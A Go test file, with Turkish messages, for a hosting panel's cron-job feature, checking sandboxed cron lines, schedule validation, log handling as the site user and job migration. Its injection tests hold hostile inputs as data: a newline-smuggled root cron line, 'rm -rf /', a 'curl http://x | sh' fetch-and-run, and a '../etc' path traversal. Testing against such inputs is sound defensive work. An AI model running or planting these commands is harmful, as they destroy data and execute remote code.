package agent

import (
	"context"
	"strings"
	"testing"

	"github.com/bektos/bektos/internal/sites"
)

// cronHost serves `cat` from the files the agent wrote, like a real disk would.
type cronHost struct{ *bkHost }

func (c *cronHost) Run(ctx context.Context, stdin, name string, args ...string) (string, error) {
	if name == "cat" {
		c.bkHost.rec("cat " + strings.Join(args, " "))
		if v, ok := c.fakeHost.files[args[len(args)-1]]; ok {
			return v, nil
		}
		return "", errNo
	}
	if name == "runuser" && len(args) > 3 && args[3] == "stat" { // the log size is read as the site user
		c.bkHost.rec(name + " " + strings.Join(args, " "))
		return c.bkHost.statOut, nil
	}
	return c.bkHost.Run(ctx, stdin, name, args...)
}

func newCron(wp bool) (*Linux, *cronHost) {
	h := &cronHost{&bkHost{fakeHost: newFake(), wp: wp, app: !wp}}
	h.bkHost.statOut = "10"
	return &Linux{H: h}, h
}

func TestCronAddWritesFileAsSiteUser(t *testing.T) {
	l, h := newCron(true)
	res, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "*/15  *  * * *", Command: "php cleanup.php --pct=50%", Label: "temizlik"}})
	if err != nil || len(res.Jobs) != 1 {
		t.Fatalf("%v %+v", err, res)
	}
	id, jid := ident("ornek.com"), res.Jobs[0].ID
	f := h.files["/etc/cron.d/bektos-"+id]
	for _, w := range []string{"*/15 * * * * root /usr/bin/systemd-run ", "-p User=" + id + " ", "-p ProtectSystem=strict", "-p NoNewPrivileges=true",
		"-p PrivateTmp=true", "-p ReadWritePaths=/srv/sites/ornek.com ", "--unit=bektos-cron-" + id + "-" + jid + " ", "CPUQuota=100\\% ",
		" /bin/sh /etc/bektos-cron/" + id + "-" + jid + ".sh >/dev/null 2>&1 || logger "} {
		if !strings.Contains(f, w) {
			t.Fatalf("cron dosyasında %q yok: %q", w, f)
		}
	}
	if strings.Contains(f, "cleanup.php") {
		t.Fatalf("komut cron satırına girmemeli: %q", f)
	}
	scr := h.files["/etc/bektos-cron/"+id+"-"+jid+".sh"]
	if scr != "#!/bin/sh\nexec >> /srv/sites/ornek.com/cron.log 2>&1\ncd /srv/sites/ornek.com/public || exit 1\nphp cleanup.php --pct=50%\n" {
		t.Fatalf("betik: %q", scr)
	}
	if h.modes["/etc/cron.d/bektos-"+ident("ornek.com")] != 0o644 || h.modes["/var/lib/bektos/cron/ornek.com.json"] != 0o600 {
		t.Fatal("dosya izinleri yanlış")
	}
	// second call reads state back
	res, _ = l.Cron("ornek.com", sites.CronOp{Op: "list"})
	if len(res.Jobs) != 1 || res.Jobs[0].Label != "temizlik" {
		t.Fatalf("%+v", res)
	}
}

func TestCronRejectsBadInput(t *testing.T) {
	l, h := newCron(true)
	for _, j := range []sites.CronJob{
		{Schedule: "* * * *", Command: "x"},
		{Schedule: "61 * * * *", Command: "x"},
		{Schedule: "* * * * mon", Command: "x"},
		{Schedule: "*/0 * * * *", Command: "x"},
		{Schedule: "5-1 * * * *", Command: "x"},
		{Schedule: "* * * * *", Command: "x\n* * * * * root evil"},
		{Schedule: "* * * * *", Command: ""},
		{Schedule: "* * * * *", Command: strings.Repeat("a", 501)},
		{Schedule: "* * * * *", Command: "x", Label: "a\nb"},
	} {
		if _, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &j}); err == nil {
			t.Errorf("kabul edildi: %+v", j)
		}
	}
	if len(h.files) != 0 {
		t.Fatal("geçersiz girdi dosya yazdırdı")
	}
	if _, err := l.Cron("../etc", sites.CronOp{Op: "list"}); err == nil {
		t.Fatal("geçersiz alan adı")
	}
}

func TestCronLimitDeleteAndLast(t *testing.T) {
	l, h := newCron(false)
	for i := 0; i < sites.MaxCronJobs; i++ {
		if _, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@daily", Command: "node job.js"}}); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@daily", Command: "x"}}); err == nil {
		t.Fatal("sınır aşıldı")
	}
	res, _ := l.Cron("ornek.com", sites.CronOp{Op: "list"})
	for _, j := range res.Jobs {
		if scr := h.files["/etc/bektos-cron/"+ident("ornek.com")+"-"+j.ID+".sh"]; !strings.Contains(scr, "\ncd /srv/sites/ornek.com || exit 1\n") {
			t.Fatalf("uygulama sitesi ana klasörde çalışmalı: %q", scr)
		}
	}
	for _, j := range res.Jobs {
		if _, err := l.Cron("ornek.com", sites.CronOp{Op: "delete", ID: j.ID}); err != nil {
			t.Fatal(err)
		}
	}
	if len(h.removed) == 0 || h.removed[len(h.removed)-1] != "/etc/cron.d/bektos-"+ident("ornek.com") {
		t.Fatalf("son görev silinince cron dosyası kalkmalı: %v", h.removed)
	}
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "delete", ID: "zzzzzzzz"}); err == nil {
		t.Fatal("olmayan görev")
	}
}

func TestWPCronSwitch(t *testing.T) {
	l, h := newCron(true)
	res, err := l.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: true})
	if err != nil || !res.WPCron {
		t.Fatalf("%v %+v", err, res)
	}
	if !strings.Contains(h.files["/etc/bektos-cron/"+ident("ornek.com")+"-wpcron.sh"], "wp cron event run --due-now --path=/srv/sites/ornek.com/public\n") {
		t.Fatal("wp-cron işi yazılmadı")
	}
	if i, j := idx(h.fakeHost, "config set DISABLE_WP_CRON true --raw --anchor=require_once ABSPATH"), idx(h.fakeHost, "runuser -u "+ident("ornek.com")); i < 0 || j < 0 {
		t.Fatalf("wp-config ayarı site kullanıcısıyla yapılmalı: %v", h.cmds)
	}
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "delete", ID: "wpcron"}); err == nil {
		t.Fatal("wpcron işi normal silmeyle kalkmamalı")
	}
	res, err = l.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: false})
	if err != nil || res.WPCron || len(res.Jobs) != 0 {
		t.Fatalf("%v %+v", err, res)
	}
	if idx(h.fakeHost, "config set DISABLE_WP_CRON false --raw --anchor=require_once ABSPATH") < 0 {
		t.Fatal("WordPress tetiklemesi geri verilmeli")
	}
	// failure to restore the trigger must keep the job (nothing would run otherwise)
	// switching on that fails leaves nothing behind
	h.failOn = "DISABLE_WP_CRON true"
	l3, h3 := newCron(true)
	h3.failOn = "DISABLE_WP_CRON true"
	if _, err := l3.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: true}); err == nil {
		t.Fatal("hata beklenirdi")
	}
	if r, _ := l3.Cron("ornek.com", sites.CronOp{Op: "list"}); r.WPCron || len(r.Jobs) != 0 {
		t.Fatalf("başarısız açma geri alınmalı: %+v", r)
	}
	h.failOn = ""
	l.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: true})
	h.failOn = "DISABLE_WP_CRON false"
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: false}); err == nil {
		t.Fatal("hata beklenirdi")
	}
	h.failOn = ""
	if res, _ := l.Cron("ornek.com", sites.CronOp{Op: "list"}); !res.WPCron {
		t.Fatal("hata sonrası iş silinmemeli")
	}
	l2, _ := newCron(false)
	if _, err := l2.Cron("ornek.com", sites.CronOp{Op: "wpcron", Enabled: true}); err == nil {
		t.Fatal("WordPress dışında olmaz")
	}
}

func TestCronLogTrim(t *testing.T) {
	l, h := newCron(true)
	h.statOut = "2000000"
	l.Cron("ornek.com", sites.CronOp{Op: "list"})
	u := ident("ornek.com")
	if idx(h.fakeHost, "runuser -u "+u+" -- truncate -s 0 -- /srv/sites/ornek.com/cron.log") < 0 {
		t.Fatalf("büyük günlük site kullanıcısıyla kısaltılmalı: %v", h.cmds)
	}
	for _, c := range h.cmds {
		if strings.HasPrefix(c, "truncate ") || strings.HasPrefix(c, "stat ") || strings.HasPrefix(c, "tail ") {
			t.Fatalf("log işlemi root olarak yapılmamalı: %q", c)
		}
	}
}

// cron.log sits in a directory the site user controls: reading it as root would follow a planted symlink.
func TestCronLogReadAsSiteUser(t *testing.T) {
	l, h := newCron(true)
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "log"}); err != nil {
		t.Fatal(err)
	}
	if idx(h.fakeHost, "runuser -u "+ident("ornek.com")+" -- tail -c 20000 -- /srv/sites/ornek.com/cron.log") < 0 {
		t.Fatalf("log site kullanıcısıyla okunmalı: %v", h.cmds)
	}
	for _, c := range h.cmds {
		if strings.HasPrefix(c, "tail ") {
			t.Fatalf("root tail: %q", c)
		}
	}
}

func TestScheduleValidatorAccepts(t *testing.T) {
	for _, s := range []string{"* * * * *", "0 3 * * *", "*/5 * * * *", "0 0 1,15 * *", "30 2 * * 1-5", "@weekly", "0 9-17/2 * * 0"} {
		if _, err := sites.ValidateSchedule(s); err != nil {
			t.Errorf("%q: %v", s, err)
		}
	}
}

// A command can contain anything on one line. None of it may reach the cron file: the line there is built from the
// schedule (validated), the site id (derived) and the job id (generated) only; the command lives in the script.
func TestCronCommandNeverReachesTheCronLine(t *testing.T) {
	evil := []string{
		`echo '; rm -rf / ;'`, `echo "$(id)"`, "echo `id`", `a; b && c | d > e`, `x # y`, `echo 100% $HOME`, `echo \`, `'`, `"`,
		`php -r 'system("id");' ; curl http://x | sh`,
	}
	l, h := newCron(true)
	for _, c := range evil {
		if _, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@daily", Command: c}}); err != nil {
			t.Fatalf("%q: %v", c, err)
		}
	}
	id := ident("ornek.com")
	f := h.files["/etc/cron.d/bektos-"+id]
	lines := 0
	for _, ln := range strings.Split(f, "\n") {
		if !strings.HasPrefix(ln, "@daily root /usr/bin/systemd-run ") {
			continue
		}
		lines++
		body := strings.NewReplacer(">/dev/null 2>&1 || logger", "", "CPUQuota=100\\%", "").Replace(ln) // the fixed parts
		for _, bad := range []string{"'", `"`, "$", "`", ";", "#", "|", ">", "<", "&", "\\", "%", "("} {
			if strings.Contains(body, bad) {
				t.Errorf("cron satırında %q var: %s", bad, ln)
			}
		}
	}
	if lines != len(evil) {
		t.Fatalf("%d satır, %d bekleniyordu:\n%s", lines, len(evil), f)
	}
	res, _ := l.Cron("ornek.com", sites.CronOp{Op: "list"})
	for i, j := range res.Jobs {
		want := "#!/bin/sh\nexec >> /srv/sites/ornek.com/cron.log 2>&1\ncd /srv/sites/ornek.com/public || exit 1\n" + evil[i] + "\n"
		if got := h.files["/etc/bektos-cron/"+id+"-"+j.ID+".sh"]; got != want {
			t.Errorf("betik %d: %q", i, got)
		}
	}
}

func TestCronDeleteDropsScripts(t *testing.T) {
	l, h := newCron(true)
	res, _ := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@daily", Command: "a"}})
	res, _ = l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@hourly", Command: "b"}})
	id, keep, drop := ident("ornek.com"), res.Jobs[0].ID, res.Jobs[1].ID
	res, err := l.Cron("ornek.com", sites.CronOp{Op: "delete", ID: drop})
	if err != nil || len(res.Jobs) != 1 {
		t.Fatalf("%v %+v", err, res)
	}
	i := idx(h.fakeHost, "find "+cronRunDir)
	if i < 0 || !strings.Contains(h.cmds[len(h.cmds)-1-lastFind(h)], "! -name "+id+"-"+keep+".sh -delete") || strings.Contains(h.cmds[i], drop+".sh -delete") {
		t.Fatalf("eski betikler silinmedi: %v", h.cmds)
	}
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "delete", ID: keep}); err != nil {
		t.Fatal(err)
	}
	last := h.cmds[len(h.cmds)-1-lastFind(h)]
	if !strings.Contains(last, "find "+cronRunDir+" -maxdepth 1 -name "+id+"-*.sh -delete") {
		t.Fatalf("son görev silinince betikler kalkmalı: %q", last)
	}
}

// lastFind counts the commands that came after the last find, so the test can address it from the end.
func lastFind(h *cronHost) int {
	for i := len(h.cmds) - 1; i >= 0; i-- {
		if strings.HasPrefix(h.cmds[i], "find ") {
			return len(h.cmds) - 1 - i
		}
	}
	return 0
}

// listHost answers the state-file listing CronReconcile starts from.
type listHost struct {
	*cronHost
	list string
}

func (l *listHost) Run(ctx context.Context, stdin, name string, args ...string) (string, error) {
	if name == "find" && len(args) > 0 && args[0] == cronState {
		return l.list, nil
	}
	return l.cronHost.Run(ctx, stdin, name, args...)
}

func TestCronReconcileConvertsOldFormatOnly(t *testing.T) {
	_, h := newCron(true)
	id := ident("ornek.com")
	jobs := `[{"id":"a1","schedule":"* * * * *","command":"php x.php"}]`
	h.files[cronState+"/ornek.com.json"] = jobs
	old := "# Yönetici: bektOS\n* * * * * " + id + " cd /srv/sites/ornek.com/public && ( php x.php ) >> /srv/sites/ornek.com/cron.log 2>&1\n"
	h.files[cronDir+"/bektos-"+id] = old
	// a suspended site: state exists but there is no cron file; it must stay without one
	h.files[cronState+"/askida.com.json"] = jobs
	l := &Linux{H: &listHost{h, cronState + "/ornek.com.json " + cronState + "/askida.com.json"}}
	if n := l.CronReconcile(); n != 1 {
		t.Fatalf("%d site dönüştü", n)
	}
	f := h.files[cronDir+"/bektos-"+id]
	if !strings.Contains(f, "systemd-run") || strings.Contains(f, "php x.php") {
		t.Fatalf("dönüşmedi: %q", f)
	}
	if !strings.Contains(h.files["/etc/bektos-cron/"+id+"-a1.sh"], "php x.php") {
		t.Fatal("betik yazılmadı")
	}
	if _, ok := h.files[cronDir+"/bektos-"+ident("askida.com")]; ok {
		t.Fatal("askıdaki siteye cron dosyası yazıldı")
	}
	if n := l.CronReconcile(); n != 0 {
		t.Fatalf("ikinci çalıştırma yeniden yazdı: %d", n)
	}
}

// The firewall keeps /etc/bektos at 0700; a site user must still reach its script, so scripts live elsewhere and the
// cron code never touches that directory.
func TestCronScriptsLiveOutsideFirewallDir(t *testing.T) {
	l, h := newCron(true)
	if _, err := l.Cron("ornek.com", sites.CronOp{Op: "add", Job: &sites.CronJob{Schedule: "@daily", Command: "x"}}); err != nil {
		t.Fatal(err)
	}
	for _, c := range h.cmds {
		if strings.HasPrefix(c, "install ") && strings.Contains(c, " /etc/bektos ") || strings.HasSuffix(c, " /etc/bektos") {
			t.Fatalf("cron /etc/bektos dizinine dokunmamalı: %s", c)
		}
	}
	if !strings.HasPrefix(cronRunDir, "/etc/bektos-") {
		t.Fatalf("betik dizini güvenlik duvarı dizininin altında: %s", cronRunDir)
	}
	if f := h.files[cronDir+"/bektos-"+ident("ornek.com")]; !strings.Contains(f, "-p ReadWritePaths=-"+sendmailState+" ") {
		t.Fatalf("e-posta sayacı dizini sandbox'a açılmalı: %q", f)
	}
}
